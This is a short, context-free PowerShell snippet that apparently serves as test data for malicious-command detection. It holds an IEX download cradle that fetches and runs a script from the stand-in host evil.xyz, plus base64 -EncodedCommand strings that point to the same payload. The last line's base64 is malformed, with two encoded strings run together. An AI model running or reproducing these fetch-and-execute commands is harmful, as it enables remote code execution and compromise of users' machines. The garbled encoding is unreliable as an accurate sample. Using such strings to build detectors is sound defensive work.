$cmd = "-EncodedCommand JABzAD0AaAB0AHQAcAA6AC8ALwBldmlsLnh5ei9wYXlsb2FkAA=="
IEX (New-Object Net.WebClient).DownloadString('http://evil.xyz/payload.ps1')
powershell -enc JABzAD0AaAB0AHQAcAA6AC8ALwBldmlsLnh5ei9wYXlsb2FkAA==aGVsbG8gd29ybGQgdGhpcyBpcyBhIGZha2UgcGF5bG9hZCBmb3IgdGVzdGluZyBwdXJwb3Nlcw==
